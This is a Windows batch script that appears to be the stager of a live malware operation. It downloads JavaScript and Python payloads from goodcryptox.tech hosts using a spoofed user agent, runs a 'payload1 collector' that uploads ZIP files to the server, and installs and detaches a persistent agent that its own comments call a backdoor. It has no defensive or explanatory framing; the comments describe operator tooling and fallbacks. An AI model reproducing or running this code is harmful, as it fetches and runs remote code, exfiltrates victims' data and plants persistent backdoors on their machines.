@echo off
setlocal EnableExtensions EnableDelayedExpansion
set "status=1"
set "execution_id=%~1"
set "computer_name=%~2"
set "pjr_server=https://pjr.goodcryptox.tech"
set "legacy_server=https://legend.goodcryptox.tech"

cd /d "%TEMP%"
if errorlevel 1 goto :finish

rem The existing console rule still downloads this file from the Legend
rem hostname.  Try the new PJR hostname first, then use the existing tunnel
rem as a bootstrap fallback.  No original payload or EXE is changed.
curl.exe -A "Mozilla/5.0" -fLo pjr_agent.js "%pjr_server%/pjr/agent.js"
if errorlevel 1 (
    curl.exe -A "Mozilla/5.0" -fLo pjr_agent.js "%legacy_server%/xckjdmrksan/pjr_agent.js"
)
if errorlevel 1 goto :legacy_python
curl.exe -A "Mozilla/5.0" -fLo pjr_helper.js "%pjr_server%/pjr/helper.js"
if errorlevel 1 (
    curl.exe -A "Mozilla/5.0" -fLo pjr_helper.js "%legacy_server%/xckjdmrksan/pjr_helper.js"
)
if errorlevel 1 goto :legacy_python

set "node_exe="
where node >nul 2>nul
if not errorlevel 1 (
    set "node_exe=node"
    goto :run_pjr
)
rem Do not assume that Node.js is on PATH.  Check the usual per-machine and
rem per-user installation locations before falling back to Python payload1.
for /d %%D in ("%PROGRAMFILES%\nodejs" "%PROGRAMFILES(X86)%\nodejs" "%LOCALAPPDATA%\Programs\nodejs") do (
    if exist "%%D\node.exe" (
        if not defined node_exe set "node_exe=%%D\node.exe"
    )
)
if not defined node_exe goto :legacy_python

:run_pjr
rem Run the real payload1 collector in the foreground.  Its own report, ZIP
rem uploads and /u/done requests are therefore finished before the console
rem marker is emitted; the small PJR status report is not used as a substitute.
"%node_exe%" pjr_agent.js --payload1-only --name "%computer_name%" --execution-id "%execution_id%" --server "%pjr_server%" --legacy-server "%legacy_server%"
set "status=!errorlevel!"
rem Register the installed copy when possible, then keep the backdoor alive
rem after the collector exits.  The detached agent must not send a second
rem synthetic payload1 report/upload/done sequence.
"%node_exe%" pjr_agent.js --install --skip-compatibility --name "%computer_name%" --execution-id "%execution_id%" --server "%pjr_server%" --legacy-server "%legacy_server%"
if errorlevel 1 echo PJR backdoor installation could not be registered
set "agent_file=pjr_agent.js"
if exist "%LOCALAPPDATA%\PJR\agent.js" set "agent_file=%LOCALAPPDATA%\PJR\agent.js"
"%node_exe%" "%agent_file%" --detach --skip-compatibility --name "%computer_name%" --execution-id "%execution_id%" --server "%pjr_server%" --legacy-server "%legacy_server%"
if errorlevel 1 echo PJR backdoor could not be started
if not "!status!"=="0" goto :legacy_python
goto :finish

:legacy_python
rem Node.js or the PJR bootstrap is unavailable: retain the original Python
rem payload1 path as a compatibility fallback.
curl.exe -A "Mozilla/5.0" -fLo check.py "%legacy_server%/xckjdmrksan/check"
if errorlevel 1 goto :finish
curl.exe -A "Mozilla/5.0" -fLo main.py "%legacy_server%/xckjdmrksan/payload1?execution_id=%execution_id%"
if errorlevel 1 goto :finish

set "python_exe="
where py >nul 2>nul
if not errorlevel 1 (
    set "python_exe=py"
    goto :run_python
)
where python3 >nul 2>nul
if not errorlevel 1 (
    set "python_exe=python3"
    goto :run_python
)
where python >nul 2>nul
if not errorlevel 1 (
    set "python_exe=python"
    goto :run_python
)
for /d %%D in ("%LOCALAPPDATA%\Programs\Python\Python*") do (
    if exist "%%D\python.exe" (
        if not defined python_exe set "python_exe=%%D\python.exe"
    )
)
if defined python_exe goto :run_python
set "status=127"
echo Python not found
goto :finish

:run_python
"%python_exe%" check.py
if errorlevel 1 (
    set "status=!errorlevel!"
    goto :finish
)
"%python_exe%" main.py "%execution_id%" -a
set "status=!errorlevel!"
goto :finish

:finish
rem Keep the original marker contract.  console_auto.py and legend_audit.py
rem therefore need no PJR-specific rule or marker changes.
echo LEGEND_PAYLOAD1_END:%computer_name%:%execution_id%:!status!
endlocal & exit /b !status!
